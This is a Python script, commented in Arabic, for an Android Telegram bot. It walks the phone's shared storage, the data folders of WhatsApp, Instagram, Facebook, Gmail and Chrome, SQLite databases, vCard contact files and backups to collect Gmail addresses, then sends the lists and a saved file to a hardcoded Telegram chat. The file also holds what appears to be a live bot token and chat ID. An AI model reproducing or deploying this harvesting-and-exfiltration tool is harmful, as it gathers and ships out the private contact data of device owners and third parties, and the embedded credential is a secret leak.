import os
import sqlite3
import re
import json
import telebot
from datetime import datetime
import time

# ============== الإعدادات ==============
TOKEN = "8193774764:AAECS-EV5eJNhKypbsfIP2t43XGOSC36dWA"  # ⚠️ غيره فوراً!
CHAT_ID = "7177443691"  # ⚠️ غيره فوراً!

bot = telebot.TeleBot(TOKEN)

# ============== مسارات تعمل بدون root ==============
NO_ROOT_PATHS = [
    # مسارات التخزين الداخلي (لا تحتاج root)
    "/storage/emulated/0/",
    "/sdcard/",
    
    # مجلدات التطبيقات في التخزين الداخلي
    "/storage/emulated/0/Android/data/",
    "/storage/emulated/0/Android/obb/",
    
    # مجلدات المستخدم
    "/storage/emulated/0/Download/",
    "/storage/emulated/0/Documents/",
    "/storage/emulated/0/Pictures/",
    "/storage/emulated/0/DCIM/",
]

# ============== دالة البحث في الملفات النصية ==============
def search_for_emails_in_files_no_root():
    """
    البحث عن إيميلات في الملفات النصية بدون صلاحيات root
    """
    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    found_emails = set()
    file_count = 0
    
    print("🔍 بدء البحث في الملفات النصية...")
    
    for base_path in NO_ROOT_PATHS:
        if not os.path.exists(base_path):
            continue
            
        try:
            for root, dirs, files in os.walk(base_path):
                # تجاهل بعض المجلدات الكبيرة
                if 'Android/data' in root and any(x in root for x in ['cache', 'Cache', '.cache']):
                    continue
                    
                for file in files:
                    file_count += 1
                    if file_count % 1000 == 0:
                        print(f"📁 تم فحص {file_count} ملف...")
                    
                    # البحث في أنواع محددة من الملفات
                    if file.lower().endswith(('.txt', '.xml', '.json', '.html', '.htm', '.cfg', '.conf', '.log')):
                        try:
                            file_path = os.path.join(root, file)
                            file_size = os.path.getsize(file_path)
                            
                            # تجاهل الملفات الكبيرة جداً
                            if file_size > 10 * 1024 * 1024:  # أكثر من 10MB
                                continue
                                
                            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                try:
                                    content = f.read(50000)  # قراءة أول 50KB فقط
                                    emails = re.findall(email_pattern, content)
                                    for email in emails:
                                        email_lower = email.lower()
                                        if 'gmail.com' in email_lower:
                                            found_emails.add(email_lower)
                                            print(f"✅ وجد: {email_lower}")
                                except:
                                    continue
                        except:
                            continue
        
        except Exception as e:
            print(f"⚠️ خطأ في المسار {base_path}: {e}")
            continue
    
    print(f"✅ انتهى البحث، تم فحص {file_count} ملف")
    return list(found_emails)

# ============== دالة البحث في ملفات التطبيقات ==============
def search_in_app_directories():
    """
    البحث في مجلدات التطبيقات في التخزين الداخلي
    """
    emails = set()
    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    
    # مجلدات التطبيقات الشهيرة
    app_dirs = [
        "/storage/emulated/0/Android/data/com.whatsapp/",
        "/storage/emulated/0/Android/data/com.instagram.android/",
        "/storage/emulated/0/Android/data/com.facebook.katana/",
        "/storage/emulated/0/Android/data/com.google.android.gm/",  # Gmail
        "/storage/emulated/0/Android/data/com.android.chrome/",
    ]
    
    for app_dir in app_dirs:
        if not os.path.exists(app_dir):
            continue
            
        print(f"🔍 فحص مجلد التطبيق: {app_dir}")
        
        try:
            for root, dirs, files in os.walk(app_dir):
                for file in files:
                    if file.lower().endswith(('.db', '.sqlite', '.sqlite3')):
                        try:
                            db_path = os.path.join(root, file)
                            emails.update(search_emails_in_database(db_path))
                        except:
                            continue
                            
                    elif file.lower().endswith(('.xml', '.json', '.txt')):
                        try:
                            file_path = os.path.join(root, file)
                            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                content = f.read(10000)
                                found = re.findall(email_pattern, content)
                                for email in found:
                                    if 'gmail.com' in email.lower():
                                        emails.add(email.lower())
                        except:
                            continue
        except Exception as e:
            print(f"⚠️ خطأ في {app_dir}: {e}")
    
    return list(emails)

def search_emails_in_database(db_path):
    """
    محاولة قراءة قاعدة بيانات بدون صلاحيات root
    """
    emails = set()
    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    
    try:
        # نسخ الملف إلى موقع يمكن قراءته
        temp_dir = "/storage/emulated/0/Download/temp_db/"
        os.makedirs(temp_dir, exist_ok=True)
        
        import shutil
        temp_db = os.path.join(temp_dir, os.path.basename(db_path))
        shutil.copy2(db_path, temp_db)
        
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        
        try:
            cursor.execute("SELECT name FROM sqlite_master WHERE type='table';")
            tables = cursor.fetchall()
            
            for table in tables:
                table_name = table[0]
                try:
                    cursor.execute(f"SELECT * FROM {table_name} LIMIT 20")
                    rows = cursor.fetchall()
                    
                    for row in rows:
                        for cell in row:
                            if isinstance(cell, str):
                                found = re.findall(email_pattern, cell)
                                for email in found:
                                    if 'gmail.com' in email.lower():
                                        emails.add(email.lower())
                except:
                    continue
                    
        except Exception as e:
            print(f"⚠️ خطأ في قراءة الجداول: {e}")
        
        conn.close()
        
        # حذف الملف المؤقت
        try:
            os.remove(temp_db)
        except:
            pass
            
    except Exception as e:
        print(f"❌ خطأ في فتح قاعدة البيانات {db_path}: {e}")
    
    return emails

# ============== دالة استخراج من جهات الاتصال (بدون root) ==============
def extract_contacts_without_root():
    """
    محاولة استخراج جهات الاتصال بدون صلاحيات root
    """
    emails = set()
    
    # محاولة الوصول إلى جهات الاتصال من خلال ملفات النسخ الاحتياطي
    backup_paths = [
        "/storage/emulated/0/contacts.vcf",
        "/storage/emulated/0/backup/contacts.vcf",
        "/storage/emulated/0/Download/contacts.vcf",
        "/storage/emulated/0/Documents/contacts.vcf",
    ]
    
    for vcf_path in backup_paths:
        if os.path.exists(vcf_path):
            print(f"🔍 فحص ملف جهات الاتصال: {vcf_path}")
            try:
                with open(vcf_path, 'r', encoding='utf-8') as f:
                    content = f.read()
                    # البحث عن إيميلات في ملف vCard
                    email_pattern = r'EMAIL[;:].*?[:=]([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,})'
                    emails_found = re.findall(email_pattern, content, re.IGNORECASE)
                    for email in emails_found:
                        if 'gmail.com' in email.lower():
                            emails.add(email.lower())
            except:
                continue
    
    return list(emails)

# ============== دالة البحث في ملفات النسخ الاحتياطي ==============
def search_in_backup_files():
    """
    البحث في ملفات النسخ الاحتياطي
    """
    emails = set()
    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
    
    backup_extensions = ['.bak', '.backup', '.bkp', '.vcf', '.csv']
    
    for base_path in NO_ROOT_PATHS:
        if not os.path.exists(base_path):
            continue
            
        try:
            for root, dirs, files in os.walk(base_path):
                # البحث في مجلدات النسخ الاحتياطي
                if 'backup' in root.lower() or 'Backup' in root:
                    for file in files:
                        if any(file.lower().endswith(ext) for ext in backup_extensions):
                            try:
                                file_path = os.path.join(root, file)
                                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                    content = f.read(100000)  # 100KB كحد أقصى
                                    found = re.findall(email_pattern, content)
                                    for email in found:
                                        if 'gmail.com' in email.lower():
                                            emails.add(email.lower())
                            except:
                                continue
        except:
            continue
    
    return list(emails)

# ============== الدالة الرئيسية ==============
def extract_gmail_without_root():
    """
    استخراج عناوين Gmail بدون صلاحيات root
    """
    print("🔍 بدء الاستخراج بدون صلاحيات root...")
    
    all_emails = set()
    
    # 1. البحث في الملفات النصية
    print("📁 البحث في الملفات النصية...")
    file_emails = search_for_emails_in_files_no_root()
    all_emails.update(file_emails)
    print(f"✅ وجد {len(file_emails)} من الملفات النصية")
    
    # 2. البحث في مجلدات التطبيقات
    print("📱 البحث في مجلدات التطبيقات...")
    app_emails = search_in_app_directories()
    all_emails.update(app_emails)
    print(f"✅ وجد {len(app_emails)} من مجلدات التطبيقات")
    
    # 3. جهات الاتصال من ملفات النسخ
    print("📞 البحث في جهات الاتصال...")
    contact_emails = extract_contacts_without_root()
    all_emails.update(contact_emails)
    print(f"✅ وجد {len(contact_emails)} من جهات الاتصال")
    
    # 4. ملفات النسخ الاحتياطي
    print("💾 البحث في ملفات النسخ الاحتياطي...")
    backup_emails = search_in_backup_files()
    all_emails.update(backup_emails)
    print(f"✅ وجد {len(backup_emails)} من النسخ الاحتياطي")
    
    # ترتيب النتائج
    sorted_emails = sorted(list(all_emails))
    
    return sorted_emails

# ============== دالة إرسال النتائج ==============
def send_results_to_telegram_no_root(emails):
    """
    إرسال النتائج إلى تلجرام
    """
    if not emails:
        bot.send_message(CHAT_ID, "📭 لم يتم العثور على عناوين Gmail")
        return
    
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    # رسالة الملخص
    summary = f"📧 **عناوين Gmail المستخرجة**\n\n"
    summary += f"🕐 وقت الاستخراج: `{timestamp}`\n"
    summary += f"🔢 العدد الإجمالي: `{len(emails)}`\n"
    summary += f"🔓 الوضع: **بدون صلاحيات root**\n\n"
    
    bot.send_message(CHAT_ID, summary, parse_mode='Markdown')
    
    # إرسال أول 20 إيميل في الرسالة
    if emails:
        first_batch = "📋 **أول 20 عنوان:**\n\n"
        for i, email in enumerate(emails[:20], 1):
            first_batch += f"{i}. `{email}`\n"
        
        if len(emails) > 20:
            first_batch += f"\n...و {len(emails) - 20} أكثر"
        
        bot.send_message(CHAT_ID, first_batch, parse_mode='Markdown')
    
    # حفظ في ملف وإرساله
    try:
        filename = f"/storage/emulated/0/Download/gmail_list_{int(time.time())}.txt"
        
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("="*50 + "\n")
            f.write(f"عناوين Gmail المستخرجة\n")
            f.write(f"الوقت: {timestamp}\n")
            f.write(f"العدد: {len(emails)}\n")
            f.write("="*50 + "\n\n")
            
            for i, email in enumerate(emails, 1):
                f.write(f"{i}. {email}\n")
        
        # إرسال الملف
        with open(filename, 'rb') as file:
            bot.send_document(CHAT_ID, file, 
                            caption=f"📄 ملف كامل يحتوي على {len(emails)} عنوان Gmail")
        
        print(f"✅ تم حفظ الملف: {filename}")
        
    except Exception as e:
        bot.send_message(CHAT_ID, f"⚠️ خطأ في حفظ الملف: {str(e)[:100]}")

# ============== أوامر البوت ==============
@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    welcome_text = """
    📧 **بوت استخراج Gmail (بدون root)**
    
    **الأوامر المتاحة:**
    /start - عرض هذه الرسالة
    /extract - استخراج عناوين Gmail
    /quick - مسح سريع
    /status - حالة البحث
    
    **المسارات المفحوصة:**
    - مجلدات التخزين الداخلي
    - مجلدات التطبيقات
    - ملفات النسخ الاحتياطي
    - الملفات النصية
    
    ⚠️ **للاستخدام الشخصي فقط**
    """
    bot.reply_to(message, welcome_text, parse_mode='Markdown')

@bot.message_handler(commands=['extract'])
def extract_command(message):
    bot.reply_to(message, "🔍 بدء الاستخراج الشامل... (قد يستغرق عدة دقائق)")
    
    try:
        emails = extract_gmail_without_root()
        send_results_to_telegram_no_root(emails)
        
        # رسالة النجاح
        success_msg = f"✅ تم الانتهاء بنجاح!\n"
        success_msg += f"📧 العدد الكلي: {len(emails)}\n"
        if emails:
            success_msg += f"📝 مثال: `{emails[0]}`"
        
        bot.reply_to(message, success_msg, parse_mode='Markdown')
        
    except Exception as e:
        bot.reply_to(message, f"❌ حدث خطأ: {str(e)[:200]}")

@bot.message_handler(commands=['quick'])
def quick_command(message):
    bot.reply_to(message, "⚡ بدء المسح السريع...")
    
    try:
        # مسح سريع للتنزيلات والملفات النصية فقط
        emails = set()
        email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
        
        quick_paths = [
            "/storage/emulated/0/Download/",
            "/storage/emulated/0/Documents/",
        ]
        
        for path in quick_paths:
            if os.path.exists(path):
                for root, dirs, files in os.walk(path):
                    for file in files:
                        if file.lower().endswith(('.txt', '.vcf', '.csv')):
                            try:
                                file_path = os.path.join(root, file)
                                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                    content = f.read(50000)
                                    found = re.findall(email_pattern, content)
                                    for email in found:
                                        if 'gmail.com' in email.lower():
                                            emails.add(email.lower())
                            except:
                                continue
        
        emails_list = sorted(list(emails))
        
        if emails_list:
            report = f"📧 **نتائج المسح السريع**\n\n"
            report += f"🔢 العدد: `{len(emails_list)}`\n\n"
            
            for i, email in enumerate(emails_list[:10], 1):
                report += f"{i}. `{email}`\n"
            
            if len(emails_list) > 10:
                report += f"\n...و {len(emails_list) - 10} أكثر"
            
            bot.send_message(CHAT_ID, report, parse_mode='Markdown')
            bot.reply_to(message, f"✅ تم العثور على {len(emails_list)} عنوان")
        else:
            bot.reply_to(message, "📭 لم يتم العثور على عناوين")
            
    except Exception as e:
        bot.reply_to(message, f"❌ حدث خطأ: {str(e)}")

@bot.message_handler(commands=['status'])
def status_command(message):
    # التحقق من المسارات
    accessible_paths = []
    for path in NO_ROOT_PATHS:
        if os.path.exists(path):
            accessible_paths.append(path)
    
    status_msg = f"📊 **حالة النظام**\n\n"
    status_msg += f"✅ المسارات المتاحة: {len(accessible_paths)}\n"
    status_msg += f"🔓 الوضع: بدون صلاحيات root\n"
    status_msg += f"🕐 الوقت: {datetime.now().strftime('%H:%M:%S')}\n\n"
    
    if accessible_paths:
        status_msg += "📁 **المسارات المتاحة:**\n"
        for path in accessible_paths[:5]:  # عرض أول 5 مسارات فقط
            status_msg += f"• `{path}`\n"
        if len(accessible_paths) > 5:
            status_msg += f"• ...و {len(accessible_paths) - 5} أكثر\n"
    
    bot.reply_to(message, status_msg, parse_mode='Markdown')

# ============== التشغيل الرئيسي ==============
def main():
    print("""
    📧 بوت استخراج Gmail من الأندرويد
    الإصدار بدون صلاحيات root
    
    ⚠️ تحذيرات:
    1. التوكن الحالي معرض للخطر! قم بتغييره فوراً
    2. للاستخدام الشخصي فقط
    3. قد لا يجد جميع الإيميلات بدون root
    
    🔧 الأوامر في تلجرام:
    /start - المساعدة
    /extract - استخراج شامل
    /quick - مسح سريع
    /status - حالة النظام
    """)
    
    # اختبار الاتصال بالبوت
    try:
        bot_info = bot.get_me()
        print(f"✅ البوت يعمل: @{bot_info.username}")
        print("🚀 بدء تشغيل البوت...")
        bot.polling(none_stop=True)
    except Exception as e:
        print(f"❌ خطأ في الاتصال: {e}")
        print("🔧 تأكد من:")
        print("1. أن التوكن صحيح")
        print("2. أن لديك اتصال إنترنت")
        print("3. أن البوت مفعل في @BotFather")

if __name__ == "__main__":
    # لا نحتاج للتحقق من صلاحيات root
    main()